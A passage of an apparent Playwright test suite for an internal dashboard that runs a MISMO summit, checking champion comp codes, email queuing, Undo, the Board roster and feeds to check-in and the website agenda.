    expect(s.store['sponsor-email'].docs['sponsor-email/main'].subject === 'Your {summit} Registrants', 'the wording was not saved');
    win = (((await feed()) || {}).summits || []).find(x => x.venue === 'nola');
    expect(win && /^Your .+ Registrants$/.test(win.subject || ''), 'the feed did not pick up the new wording: ' + (win && win.subject));
    /* a test goes to the signed-in person only */
    await s.page.locator('#rg-spon button', { hasText: 'Send a Test to Me' }).click();
    await s.page.waitForTimeout(1500);
    const q = ((s.store['feed-speaker-email'] || {}).doc || {}).requests || [];
    const tq = q.find(r => /^sp-test-/.test(r.id));
    expect(tq && tq.to === 'tester@example.org' && /^\[Test\] /.test(tq.subject) && /Kelly Bradshaw/.test(tq.html), 'the test was not queued to the signed-in person only: ' + JSON.stringify(tq || q).slice(0, 300));
    noErrors(s.errs); await s.close();
  });

  /* 20. Champion codes: the list from Member 360, Bernie's note, the code email, a virtual request, codes used */
  await check('Champion codes from Member 360 to the champion', async () => {
    const orgs = { orgs: [
      { k: 'c111', cid: '111', name: 'Alpha Lending', level: 'Associate', people: [{ email: 'ann.alpha@alpha.example', roles: ['Primary'] }, { email: 'bob.beta@alpha.example', roles: ['Alternate'] }, { email: 'vip@alpha.example', roles: ['VIP'] }, { email: 'mo.market@alpha.example', roles: ['Marketing'] }] },
      { k: 'c222', cid: '222', name: 'Bravo Tech', level: 'Chair', people: [{ email: 'cara@bravo.example', roles: ['Primary', 'Billing'] }] }] };
    const H = 'registration_id,name,company,email,format,order_date,reg_revenue,title,company_type,paid_comp,member_class,meeting_id,meeting,meeting_date,status,campaign_code';
    const csv = [H,
      '1,One,Alpha Lending,o@a.example,In-Person,2026-10-01,0,,,Comp,,82690,MISMO Winter Summit,2027-01-11,SHIPPED,MISMOCALPHA',
      '2,Two,Alpha Lending,t@a.example,Virtual,2026-10-02,0,,,Comp,,83115,MISMO Winter Summit Virtual,2027-01-11,SHIPPED,MISMOCALPHAV',
      '3,Three,Alpha Lending,x@a.example,In-Person,2026-10-03,0,,,Comp,,82690,MISMO Winter Summit,2027-01-11,CANCELLED,MISMOCALPHA'].join('\r\n');
    const store = {
      champions: { items: [{ name: 'Alpha Lending', level: 'Associate', type: 'Lender' }, { name: 'Bravo Tech', level: 'Chair', type: 'Industry' }, { name: 'Gamma Bank', level: 'Corporate', type: 'Lender' }], at: '2026-10-30T00:00:00Z' },
      orgsdata: { chunked: { ver: 'v1', n: 1 } }, 'orgsdata--v1-0': { s: JSON.stringify(orgs) },
      'feed-registration-pull': { doc: { name: 'r.csv', receivedAt: '2026-10-30T11:00:00Z', csv } }
    };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(9000);
    const codes = () => s.store['champion-codes'] && s.store['champion-codes'].docs['champion-codes/nola'];
    let d = codes();
    expect(d && d.rows && d.rows.c111 && d.rows.c222 && !d.rows.cundefined && Object.keys(d.rows).length === 2, 'the champions did not come from Member 360: ' + JSON.stringify(d).slice(0, 300));
    expect(d.rows.c111.to === 'ann.alpha@alpha.example; bob.beta@alpha.example; mo.market@alpha.example' && d.rows.c222.to === 'cara@bravo.example' && d.rows.c111.comps === 2 && d.rows.c222.comps === 6, 'contacts or comps are wrong: ' + JSON.stringify(d.rows).slice(0, 400));
    const q = () => (((s.store['feed-speaker-email'] || {}).doc || {}).requests || []);
    const ask = q().find(r => /Champion Codes to Set Up/.test(r.subject));
    expect(ask && ask.to === 'jcritchley@mismo.org' && /^\[Test\]/.test(ask.subject) && /Alpha Lending/.test(ask.html) && /bjordan@mba\.org/.test(ask.html), 'Bernie\'s list did not go (to Jonna, as a test): ' + JSON.stringify(q().map(r => [r.to, r.subject])));
    /* Registration shows the list read-only (Nov 19): Bernie enters the code and confirms on his Registration Desk */
    expect(await s.page.evaluate(() => { const i = document.querySelector('#ch-body input[placeholder="Campaign code"]'); return !!i && i.disabled && !document.querySelector('#ch-body .ch-acts'); }), 'codes can still be entered on Registration');
    await s.page.evaluate(() => { window.ResourcesSession.current = () => ({ email: 'bjordan@mba.org', name: 'Bernardo Jordan' }); window.__hqGo('desk'); });
    await s.page.waitForTimeout(1500);
    const row = s.page.locator('#ch-body tr', { hasText: 'Alpha Lending' });
    await row.locator('input[placeholder="Campaign code"]').fill('MISMOCALPHA'); await row.locator('input[placeholder="Campaign code"]').press('Enter');
    await s.page.waitForTimeout(1500);
    const bern = async () => s.page.evaluate(() => { const b = [...document.querySelectorAll('#rg-champ .ch-tile')].find(x => /For Bernie/i.test(x.innerText)); return +b.querySelector('.v').textContent; });
    expect(await bern() === 2, 'a champion left For Bernie when a code was typed in, before Confirm & Send');
    await s.page.locator('#ch-body tr', { hasText: 'Alpha Lending' }).locator('button', { hasText: 'Confirm & Send' }).click();
    await s.page.waitForTimeout(2000);
    const mail = q().find(r => /Champion Code$/.test(r.subject) && /MISMOCALPHA/.test(r.html));
    expect(mail && mail.to === 'jcritchley@mismo.org' && /^\[Test\]/.test(mail.subject) && /Kelly Bradshaw/.test(mail.html) && /champion\.html\?t=/.test(mail.html) && /ann\.alpha@alpha\.example/.test(mail.html) && /Ann, Bob and Mo/.test(mail.html),
      'the code email is not right: ' + JSON.stringify(mail || q().map(r => r.subject)).slice(0, 400));
    d = codes(); expect(d.rows.c111.sentAt && d.rows.c111.code === 'MISMOCALPHA', 'the send was not recorded');
    expect(await bern() === 1, 'a champion stayed on For Bernie after Confirm & Send');
    /* the form link's code, and the flow's lookup */
    const form = s.store['feed-champion-form'] && s.store['feed-champion-form'].doc;
    expect(form && form.tokens && form.tokens[d.rows.c111.tok] && form.tokens[d.rows.c111.tok].company === 'Alpha Lending' && form.to === 'jcritchley@mismo.org' && /\{company\}/.test(form.html), 'the champion form feed is not right: ' + JSON.stringify(form).slice(0, 300));
    /* a virtual request comes back */
    await s.page.evaluate(async t => { const db = await window.claude.use('db'); await db.doc('feeds/champion-answers').set({ answers: [{ t, n: '1', notes: 'For Sam', at: '2026-11-01T15:00:00Z' }] }); }, d.rows.c111.tok);
    await s.page.waitForTimeout(4000);
    d = codes(); expect(d.rows.c111.vReq && d.rows.c111.vReq.n === 1 && d.rows.c111.vReq.notes === 'For Sam', 'the virtual request did not land: ' + JSON.stringify(d.rows.c111));
    const r2 = s.page.locator('#ch-body tr', { hasText: 'Alpha Lending' });
    await r2.locator('input[placeholder="Virtual code"]').fill('MISMOCALPHAV');
    await r2.locator('button', { hasText: 'Send Virtual Code' }).click();
    await s.page.waitForTimeout(2000);
    const vm = q().find(r => /Virtual Registration Code$/.test(r.subject));
    expect(vm && /MISMOCALPHAV/.test(vm.html) && vm.to === 'jcritchley@mismo.org', 'the virtual code email did not go: ' + JSON.stringify(q().map(r => r.subject)));
    /* used, from the weekly email (the cancelled one does not count) */
    await s.page.evaluate(() => window.__champions.sync()); await s.page.waitForTimeout(3000);
    d = codes(); expect(d.rows.c111.used && d.rows.c111.used.ip === 1 && d.rows.c111.used.v === 1, 'codes used were not counted: ' + JSON.stringify(d.rows.c111.used));
    /* Nov 16: the code dragged out of its box into an address must not send */
    const n0 = q().length, r3 = () => s.page.locator('#ch-body tr', { hasText: 'Alpha Lending' });
    await r3().locator('input[placeholder="Campaign code"]').fill(''); await r3().locator('input[placeholder="Campaign code"]').press('Enter'); await s.page.waitForTimeout(800);
    await r3().locator('input[placeholder="Primary; Alternate"]').fill('ann.alpha@alMISMOCALPHApha.example; bob.beta@alpha.example'); await r3().locator('input[placeholder="Primary; Alternate"]').press('Enter'); await s.page.waitForTimeout(1200);
    await r3().locator('button', { hasText: 'Send Again' }).click(); await s.page.waitForTimeout(1500);
    expect(q().length === n0, 'a code email went with no code and a broken address');
    expect(/Check this address/.test(await r3().innerText()), 'the broken address was not flagged on the row');
    /* Amy, Nov 16: Undo puts both boxes back */
    const undoOn = () => s.page.evaluate(() => { const b = document.getElementById('hq-undo'); return !!b && !b.disabled; });
    expect(await undoOn(), 'Undo was greyed out after a Champion Codes change');
    await s.page.evaluate(() => document.getElementById('hq-undo').click()); await s.page.waitForTimeout(1500);
    await s.page.evaluate(() => document.getElementById('hq-undo').click()); await s.page.waitForTimeout(1500);
    d = codes(); expect(d.rows.c111.code === 'MISMOCALPHA' && d.rows.c111.to === 'ann.alpha@alpha.example; bob.beta@alpha.example; mo.market@alpha.example' && d.rows.c111.sentAt,
      'Undo did not put the code and the addresses back: ' + JSON.stringify({ code: d.rows.c111.code, to: d.rows.c111.to }));
    noErrors(s.errs); await s.close();
  });

  /* 22. Undo reaches General Sessions (Amy, Nov 16: it was greyed out) */
  await check('Undo takes back a General Sessions change', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', items: [
        { id: 'u1', kind: 'Keynote', title: 'Keep Me', dur: 45, people: [] },
        { id: 'u2', kind: 'Panel', title: 'Delete Me', dur: 60, people: [] }] }); });
    await s.page.waitForTimeout(2000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(3000);
    const del = () => s.page.evaluate(() => { const c = [...document.querySelectorAll('#app-gs .gs-item')].find(x => x.querySelector('.gs-title').value === 'Delete Me'); [...c.querySelectorAll('.gs-tools button')].find(b => b.title === 'Delete this segment' || b.title === 'Click again to delete').click(); });
    await del(); await s.page.waitForTimeout(200); await del(); await s.page.waitForTimeout(500);
    expect(await s.page.evaluate(() => document.querySelectorAll('#app-gs .gs-item').length) === 1, 'the segment was not deleted');
    const dbg = await s.page.evaluate(() => ({ dis: document.getElementById('hq-undo').disabled, title: document.getElementById('hq-undo').title, steps: window.__hqUndo.steps() }));
    expect(!dbg.dis && /General Sessions/.test(dbg.title), 'Undo was not lit for General Sessions after deleting a segment: ' + JSON.stringify(dbg));
    await s.page.evaluate(() => document.getElementById('hq-undo').click()); await s.page.waitForTimeout(2500);
    const titles = await s.page.evaluate(() => [...document.querySelectorAll('#app-gs .gs-title')].map(x => x.value));
    expect(titles.join('|') === 'Keep Me|Delete Me', 'Undo did not bring the segment back: ' + titles.join('|'));
    noErrors(s.errs); await s.close();
  });

  /* 23. Comp Codes on People: sponsor and Champion codes by company or person, and who used them (Amy, Nov 17) */
  await check('Comp Codes finds a company or person and who used each code', async () => {
    const orgs = { orgs: [{ k: 'c111', cid: '111', name: 'Alpha Lending', level: 'Associate', people: [{ email: 'ann.alpha@alpha.example', roles: ['Primary'] }] }] };
    const H = 'registration_id,name,company,email,format,order_date,reg_revenue,title,company_type,paid_comp,member_class,meeting_id,meeting,meeting_date,status,campaign_code';
    const csv = [H,
      '1,One Person,Alpha Lending,one@a.example,In-Person,2026-10-01,0,,,Comp,,82690,MISMO Winter Summit,2027-01-11,SHIPPED,MISMOCALPHA',
      '2,Two Person,Alpha Lending,two@a.example,Virtual,2026-10-02,0,,,Comp,,83115,MISMO Winter Summit Virtual,2027-01-11,SHIPPED,MISMOCALPHAV',
      '3,Zed Sponsor,Bravo Tech,zed@b.example,In-Person,2026-10-03,0,,,Comp,,82690,MISMO Winter Summit,2027-01-11,SHIPPED,MISMOSBRAVO',
      '4,Gone Person,Bravo Tech,gone@b.example,In-Person,2026-10-03,0,,,Comp,,82690,MISMO Winter Summit,2027-01-11,CANCELLED,MISMOSBRAVO'].join('\r\n');
    const store = {
      champions: { items: [{ name: 'Alpha Lending', level: 'Associate', type: 'Lender' }], at: '2026-10-30T00:00:00Z' },
      orgsdata: { chunked: { ver: 'v1', n: 1 } }, 'orgsdata--v1-0': { s: JSON.stringify(orgs) },
      'feed-registration-pull': { doc: { name: 'r.csv', receivedAt: '2026-11-13T11:00:00Z', csv } },
      'champion-codes': { docs: { 'champion-codes/nola': { opened: '2026-11-09', rows: { c111: { cid: '111', company: 'Alpha Lending', level: 'Associate', comps: 2, to: 'ann.alpha@alpha.example', names: 'Ann', code: 'MISMOCALPHA', sentAt: 'before' } } } } },
      'portal-applications': { docs: { 'P-9': { appNo: 'P-9', company: 'Bravo Tech, Inc.', contactEmail: 'zed@b.example', contactName: 'Zed Sponsor', status: 'Approved', level2027: 'GOLD', event: 'Winter 2027', opportunity: 'Breakfast', compCode: 'MISMOSBRAVO', numComps: 3 } } }
    };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(7000);
    await s.page.evaluate(() => window.__pane.open('people:codesOpen')); await s.page.waitForTimeout(1500);
    const txt = () => s.page.evaluate(() => (document.getElementById('hq-pane') || document.body).innerText);
    let t = await txt();
    expect(/Alpha Lending/.test(t) && /MISMOCALPHA/.test(t) && /One Person/.test(t) && /Two Person/.test(t) && /Bravo Tech/.test(t) && /MISMOSBRAVO/.test(t) && /Zed Sponsor/.test(t) && !/Gone Person/.test(t),
      'Comp Codes did not list both companies, their codes and who used them: ' + t.slice(0, 600));
    expect(/1 registered of 3/.test(t), 'the sponsor code did not count its one registration against 3 comps: ' + t.slice(0, 600));
    await s.page.locator('#hq-pane .cc-q').fill('zed'); await s.page.waitForTimeout(500);
    t = await txt();
    expect(/Bravo Tech/.test(t) && !/Alpha Lending/.test(t) && /Found by: Zed Sponsor registered with MISMOSBRAVO/.test(t), 'searching a person did not find their company: ' + t.slice(0, 500));
    noErrors(s.errs); await s.close();
  });

  /* 24. The Board comes from Leadership HQ: whoever's term covers the summit (Jonna, Nov 17) */
  await check('The Board card follows Leadership HQ\'s Board list', async () => {
    const L = (name, company, position, status, termStart, termEnd, gtype) => ({ gtype: gtype || 'board', name, company, position, status, termStart, termEnd });
    const store = {
      leaders: { docs: {
        'leaders/a': L('Tim Bowler', 'ICE Mortgage Technology', 'Director', 'active', '2024-01-01', '2027-12-31'),
        'leaders/b': L('Michele Bodda', 'Experian', 'Director', 'active', '2024-01-01', '2026-12-31'),
        'leaders/c': L('Erin Dee', 'BankSouth Mortgage', 'Director', 'active', '2027-01-01', ''),
        'leaders/d': L('Leslie Peeler', 'Cenlar FSB', 'Director', 'former', '2026-01-01', '2029-12-31'),
        'leaders/e': L('Brian Vieaux', 'MISMO', 'MISMO President', 'active', '2025-10-01', ''),
        'leaders/f': L('Rusty Emory', 'PrimeLending', 'Res Gov Committee Chair', 'active', '2024-01-01', ''),
        'leaders/g': L('Pat Chair', 'Some Co', 'Co-Chair', 'active', '2026-01-01', '', 'aof'),
        'leaders/h': Object.assign(L('Giuseppe "Joe" Lucido', 'UWM', 'Director', 'active', '2024-01-01', '2027-12-31'), { notes: 'Exiting Board 12/31/2026 (OPEN SEAT)' }),
        'leaders/i': Object.assign(L('Kevin Peranio', 'PRMG', 'Director', 'active', '2025-01-01', '2028-12-31'), { notes: 'Someone to join 01/01/2027 (2 Year Term) - Needs Approval' }) } },
      board: { docs: { 'board/nola': { att: { 'timothy-j-bowler': 'in' } } } }
    };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(9000);
    const d = s.store.board && s.store.board.docs && s.store.board.docs['board/nola'];
    const ids = d && d.roster ? d.roster.map(b => b.i) : [];
    expect(ids.slice().sort().join(',') === ['alexandra-brinton', 'erin-dee', 'kevin-peranio', 'michael-briggs', 'rusty-emory', 'timothy-j-bowler'].join(','),
      'the Board is not Leadership HQ\'s list for the summit: ' + ids.join(','));
    const tim = d.roster.find(b => b.i === 'timothy-j-bowler'), erin = d.roster.find(b => b.i === 'erin-dee'), rusty = d.roster.find(b => b.i === 'rusty-emory');
    expect(tim.e === 'timothy.bowler@ice.com' && tim.r === 'Chair' && d.att['timothy-j-bowler'] === 'in' && erin.e === '' && erin.c === 'BankSouth Mortgage' && rusty.r === 'Ex-Officio',
      'emails, roles or answers were not kept: ' + JSON.stringify({ tim, erin, rusty, att: d.att }));
    await s.page.evaluate(() => window.__pane.open('people:boardOpen')); await s.page.waitForTimeout(1200);
    const t = await s.page.evaluate(() => document.getElementById('hq-pane').innerText);
    expect(/Erin Dee/.test(t) && /No email yet/.test(t) && /Leadership HQ/.test(t) && !/Elections HQ/.test(t) && !/Michele Bodda/.test(t) && !/Leslie Peeler/.test(t) && !/Brian Vieaux/.test(t),
      'the Board card is not right: ' + t.slice(0, 500));
    expect(d.rosterFrom && d.rosterFrom.src === 'Leadership HQ', 'a new list is not saved as from Leadership HQ: ' + JSON.stringify(d.rosterFrom));
    noErrors(s.errs); await s.close();
    /* a list saved before the rename (src 'Elections HQ') is left as saved and shows as Leadership HQ (Nov 22) */
    const old = JSON.parse(JSON.stringify(d)); old.rosterFrom.src = 'Elections HQ';
    const s2 = await open(opts({ store: Object.assign({}, store, { board: { docs: { 'board/nola': old } } }) }));
    await s2.page.evaluate(() => window.__hqGo('people')); await s2.page.waitForTimeout(9000);
    await s2.page.evaluate(() => window.__pane.open('people:boardOpen')); await s2.page.waitForTimeout(1200);
    const t2 = await s2.page.evaluate(() => document.getElementById('hq-pane').innerText);
    const d2 = s2.store.board.docs['board/nola'];
    expect(/From Leadership HQ\u2019s Board list/.test(t2) && !/Elections HQ/.test(t2) && d2.rosterFrom.src === 'Elections HQ',
      'an older saved list does not show as Leadership HQ, or was rewritten: ' + JSON.stringify(d2.rosterFrom) + ' ' + t2.slice(0, 300));
    noErrors(s2.errs); await s2.close();
  });

  /* 25. TrackPod is no longer used (Jonna, Dec 11, 2026): no TrackPod Scanner Sheet download, and no template behind it */
  await check('The TrackPod Scanner Sheet is gone from Downloads', async () => {
    const s = await open(opts());
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(4000);
    const offered = await s.page.evaluate(() => [...document.querySelectorAll('body *:not(script):not(style)')].some(e => !e.children.length && /TrackPod/.test(e.textContent)));
    expect(!offered && !(await s.page.evaluate(() => !!window.__trackpod)), 'the TrackPod Scanner Sheet is still offered');
    expect(!fs.existsSync(path.join(ROOT, 'lib', 'tp-template.xlsx')), 'the TrackPod template is still in lib/');
    noErrors(s.errs); await s.close();
  });

  /* 25b. MyMISMO's Session Check-In gets the sessions scanned at the door (CN-056, Nov 27, 2026) */
  await check('MyMISMO check-in sessions match the sessions scanned at the door', async () => {
    const old = { updated: '2026-01-01T00:00:00Z', summits: { past: { sessions: [{ code: 'AICOP2026', name: 'Old', room: 'R', date: '2026-04-20', start: 540, end: 720, desc: '' }] },
      later: { sessions: [{ code: 'AICOP2028', name: 'Later', room: 'R', date: '2028-04-20', start: 540, end: 720, desc: '' }], extra: 1 } } };
    const s = await open(opts({ store: { 'feed-mymismo-checkin': old } }));
    await s.page.evaluate(() => window.__hqGo('grid'));
    for (let i = 0; i < 30 && !(((s.store['feed-mymismo-checkin'] || {}).summits || {}).nola); i++) await s.page.waitForTimeout(500);
    const feed = s.store['feed-mymismo-checkin'] || {};
    const ses = ((feed.summits || {}).nola || {}).sessions || [];
    const tp = await s.page.evaluate(() => window.__scanSessions());
    expect(feed.updated && feed.updated !== old.updated && ses.length > 5, 'the check-in feed was not written: ' + JSON.stringify(feed).slice(0, 300));
    expect(ses.length === tp.length && ses.every((x, i) => x.name === tp[i].name && x.room === tp[i].room && x.code === tp[i].stem + '2027' && x.start === tp[i].start && x.end === tp[i].end),
      'the check-in sessions are not the ones scanned at the door: ' + JSON.stringify(ses.slice(0, 2)));
    const ai = ses.find(x => x.code === 'AICOP2027');
    expect(ai && ai.date === '2027-01-11' && ai.start === 540 && ai.end === 720 && /AI Community of Practice/.test(ai.desc) && ai.room, 'the AI COP row is not right: ' + JSON.stringify(ai));
    expect(ses.every(x => /^\d{4}-\d\d-\d\d$/.test(x.date) && typeof x.desc === 'string') && ses.some(x => x.code === 'NewO2027'), 'a date or description is not in shape, or Newcomer Orientation is missing');
    expect(!ses.some(x => /General Sessions|Board of Directors|Reception|Breakfast/.test(x.name)), 'a session nobody scans reached check-in');
    expect(!feed.summits.past && feed.summits.later && feed.summits.later.extra === 1, 'a past summit was kept, or another summit was changed: ' + Object.keys(feed.summits));
    expect(!/@[a-z0-9-]+\.[a-z]{2,}/i.test(JSON.stringify(feed)), 'an email address reached the check-in feed');
    /* CN-058: each session carries its facilitator as the Schedule has it ('' for TBD, Staff or none) */
    expect(ses.every(x => typeof x.facilitator === 'string' && x.facilitator !== 'TBD' && x.facilitator !== 'Staff'), 'a session has no facilitator field, or a placeholder: ' + JSON.stringify(ses.map(x => x.facilitator)));
    expect(ses.some(x => x.facilitator), 'no workgroup carries its facilitator: ' + JSON.stringify(ses.slice(0, 3)));
    expect(ses.every((x, i) => x.facilitator === (tp[i].fac || '')), 'the facilitator is not the Schedule\'s');
    const wk = ses.find(x => /^WKSHP/.test(x.code)); expect(!wk || wk.facilitator === '', 'the Workshop got a facilitator: ' + JSON.stringify(wk));
    /* a change on the Schedule rewrites it */
    const n = s.puts.filter(x => x === 'feed-mymismo-checkin').length;
    await s.page.evaluate(() => window.__checkin.publish()); await s.page.waitForTimeout(500);
    expect(s.puts.filter(x => x === 'feed-mymismo-checkin').length === n, 'the feed was rewritten with nothing changed');
    await s.page.evaluate(() => { sessionEdits.ai = Object.assign({}, sessionEdits.ai || {}, { full: 'Artificial Intelligence COP Renamed' }); rebuildSessions(); render(); });
    for (let i = 0; i < 20 && s.puts.filter(x => x === 'feed-mymismo-checkin').length === n; i++) await s.page.waitForTimeout(500);
    const ai2 = (s.store['feed-mymismo-checkin'].summits.nola.sessions || []).find(x => x.code === 'AICOP2027');
    expect(ai2 && ai2.name === 'Artificial Intelligence COP Renamed', 'a change on the Schedule did not reach the check-in feed: ' + JSON.stringify(ai2));
    /* a new facilitator on the Schedule reaches it too */
    const n2 = s.puts.filter(x => x === 'feed-mymismo-checkin').length;
    await s.page.evaluate(() => { const p = place().ai; if (p) p.fac = 'Kelly R.'; sessionEdits.ai = Object.assign({}, sessionEdits.ai || {}, { fac: 'Kelly R.', facLock: false }); rebuildSessions(); render(); });
    for (let i = 0; i < 20 && s.puts.filter(x => x === 'feed-mymismo-checkin').length === n2; i++) await s.page.waitForTimeout(500);
    const ai3 = (s.store['feed-mymismo-checkin'].summits.nola.sessions || []).find(x => x.code === 'AICOP2027');
    expect(ai3 && ai3.facilitator === 'Kelly R.', 'a facilitator change did not reach the check-in feed: ' + JSON.stringify(ai3));
    noErrors(s.errs); await s.close();
  });

  /* 26. The Schedule's week reaches the website's agenda once switched on (website's Claude, Nov 18) */
  await check('The Schedule reaches the website agenda once switched on', async () => {
    const s = await open(opts());
    await s.page.evaluate(() => window.__hqGo('grid')); await s.page.waitForTimeout(3000);
    expect(!(s.store['feed-website-agenda']), 'the week reached the website before it was switched on');
    await s.page.click('#grid-web'); await s.page.waitForTimeout(5000);
    const g = (((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola) || {}).grid;
    const ses = (g && g.sessions) || [];
    const by = t => ses.find(x => x.title === t);
    expect(g && g.updated && ses.length > 20 && ['Monday', 'Tuesday', 'Wednesday', 'Thursday'].every(d => ses.some(x => x.day === d)), 'the week was not written: ' + JSON.stringify(g || {}).slice(0, 300));
    const ai = ses.find(x => /^Artificial Intelligence/.test(x.title));
    expect(ai && ai.date === '2027-01-11' && ai.start === '09:00' && ai.end === '12:00' && ai.type === 'Community of Practice' && ai.room && ai.status === 'confirmed', 'a workgroup row is not right: ' + JSON.stringify(ai));
    /* Nov 20: no tentative tags, and the Board is always there and confirmed */
    expect(g.sessions.every(x => x.status === 'confirmed'), 'a session went to the website as tentative');
    const bod = g.sessions.find(x => x.id === 'bod@wed');
    expect(bod && bod.day === 'Wednesday' && bod.start === '09:00' && bod.end === '12:00' && bod.type === 'Invite Only', 'the Board meeting is not Wednesday 9 to 12, invite only: ' + JSON.stringify(bod));
    const bf = await s.page.evaluate(() => (window.__resumeFunctions().functions || []).find(f => /^bod/.test(String(f.key || f.sid || ''))));
    expect(bf && bf.confirmed === true, 'the Board meeting is not confirmed on the Schedule: ' + JSON.stringify(bf && { key: bf.key, confirmed: bf.confirmed }));
    const nid = await s.page.evaluate(() => window.__scheduleAddVenue({ name: 'Test Summit', city: 'Test City', dates: 'March 1–4, 2028', rooms: [{ nm: 'Big Room', cap: 200 }, { nm: 'Boardroom', role: 'board', board: 30 }] }));
    await s.page.waitForTimeout(2500);
    const nb = await s.page.evaluate(id => (schedules[id] || {}).bod || null, nid);
    expect(nb && nb.b === 'wed-am' && nb.confirmed === true && /boardroom/.test(nb.r), 'a new summit did not get the Board meeting on its own: ' + JSON.stringify(nb));
    expect(by('Joint Committee Meeting') && by('Joint Committee Meeting').type === 'Invite Only' && !ses.some(x => /lounge|member engagement/i.test(x.title)), 'invite-only or internal items are wrong');
    expect(!/@[a-z0-9-]+\.[a-z]{2,}/i.test(JSON.stringify(g)), 'an email address reached the website');
    /* CN-067: every lunch and coffee break, on the days General Sessions does not fill */
    const row = id => ses.find(x => x.id === id);
    ['mon', 'wed', 'thu'].forEach(d => {
      const l = row('lunch@' + d), am = row('break-am@' + d), pm = row('break-pm@' + d);
      expect(l && l.type === 'Lunch' && l.title === 'Lunch' && l.start === '12:00' && l.end === '13:30' && l.status === 'confirmed', 'the ' + d + ' lunch is not 12:00 to 13:30: ' + JSON.stringify(l));
      expect(am && am.type === 'Break' && am.title === 'Morning Break' && am.start === '10:20' && am.end === '10:40', 'the ' + d + ' morning break is wrong: ' + JSON.stringify(am));
      expect(pm && pm.type === 'Break' && pm.title === 'Afternoon Break' && pm.start === '14:50' && pm.end === '15:10', 'the ' + d + ' afternoon break is wrong: ' + JSON.stringify(pm));
      expect(l.date === row('breakfast@' + d).date, 'the ' + d + ' lunch is on the wrong date');
    });
    const tue = ses.filter(x => /@tue$/.test(x.id) && /^(Lunch|Break)$/.test(x.type));
    const segs = await s.page.evaluate(() => (window.__gsSegments && window.__gsSegments('nola')) || []);
    const want = segs.filter(g => !g.web && /^(Lunch|Break)$/.test(g.kind)).length;
    expect(tue.length === want, 'Tuesday should carry the running order\'s unticked lunch and breaks (' + want + '): ' + JSON.stringify(tue));
    expect(ses.filter(x => x.type === 'Lunch' && !/@tue$/.test(x.id)).length === 3 && ses.filter(x => x.type === 'Break' && !/@tue$/.test(x.id)).length === 6, 'one lunch and two breaks a day, no more');
    /* CN-069: the Champions Lounge, from its standing room and the days it is held, no times */
    const nolaFeed = () => ((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola) || {};
    const champ = await s.page.evaluate(() => (window.__resumeFunctions().functions || []).filter(f => f.sid === 'champions').map(f => ({ day: f.day, room: f.room })));
    const lg = nolaFeed().lounges || [];
    expect(champ.length > 0 && lg.length >= 1 && lg.every(x => x.title === 'Champions Lounge' && x.room && x.desc && !('start' in x) && !('end' in x) && x.days.every(d => /^2027-01-1[1-4]$/.test(d))), 'the Champions Lounge did not reach the feed: ' + JSON.stringify(lg) + ' from ' + JSON.stringify(champ));
    expect([].concat(...lg.map(x => x.days)).length === new Set(champ.map(f => f.day)).size && lg.every(x => champ.some(f => f.room === x.room)), 'the lounge days or room do not match the Schedule: ' + JSON.stringify(lg) + ' vs ' + JSON.stringify(champ));
    /* a move on the Schedule reaches it */
    const moved = await s.page.evaluate(() => { const v = V(); const cur = standingRoomFor('champions'); const taken = STANDING_IDS.map(x => standingRoomFor(x)); const to = (v.rooms || []).find(r => r.id !== cur && taken.indexOf(r.id) < 0);
      if (!to) return null; v.standingRooms = Object.assign({}, v.standingRooms || {}, { champions: to.id }); delete (v.standingRoomAt || {}).champions; render(); window.dispatchEvent(new Event('hq:schedule')); return to.nm; });
    let tw = 0; while (moved && tw++ < 20 && !(nolaFeed().lounges || []).some(x => x.room === moved)) await s.page.waitForTimeout(500);
    expect(moved && (nolaFeed().lounges || []).length === 1 && nolaFeed().lounges[0].room === moved, 'moving the lounge did not change its room on the feed: ' + moved + ' ' + JSON.stringify(nolaFeed().lounges));
    await s.page.click('#grid-web'); await s.page.waitForTimeout(5000);
    expect(!((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola || {}).grid, 'switching it off did not take the week off');
    expect(!nolaFeed().lounges, 'switching it off left the Champions Lounge on the feed');
    noErrors(s.errs); await s.close();
  });

  /* 26a. Each meal's menu reaches the website agenda from Hotel Specs (CN-066, MyMISMO, Nov 27, 2026) */
  await check('Meal and break menus reach the website agenda from Hotel Specs', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', items: [
        { id: 'g1', kind: 'Keynote', title: 'The Year Ahead', dur: 60, web: true, people: [] },
        { id: 'g2', kind: 'Break', title: 'Networking Break', dur: 20, web: true, people: [] },
        { id: 'g3', kind: 'Lunch', title: 'Lunch', desc: 'Enjoy lunch on your own near the hotel.', dur: 60, at: '12:00', web: true, people: [] },
        { id: 'g4', kind: 'Break', title: 'Afternoon Break', dur: 20, web: true, people: [] }] }); });
    await s.page.waitForTimeout(3000); await s.page.reload();
    /* the sample data has no saved Schedule, so the page tries a few times before starting a new one */
    for (let i = 0; i < 40 && !(await s.page.evaluate(() => !!window.__scheduleLoaded)); i++) await s.page.waitForTimeout(500);
    await s.page.evaluate(() => window.__hqGo('grid')); await s.page.waitForTimeout(3000);
    await s.page.click('#grid-web'); await s.page.waitForTimeout(5000);
    const nola = () => ((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola) || {};
    const gridRow = id => ((nola().grid || {}).sessions || []).find(x => x.id === id);
    expect(gridRow('breakfast@mon') && !((nola().grid || {}).sessions || []).some(x => 'menu' in x), 'a menu went out before one was entered: ' + JSON.stringify(gridRow('breakfast@mon')));
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(4000);
    const gsSes = () => ((nola().gs || {}).sessions || []);
    /* CN-067: lunch on your own reads as General Sessions' lunch, once that reaches the website */
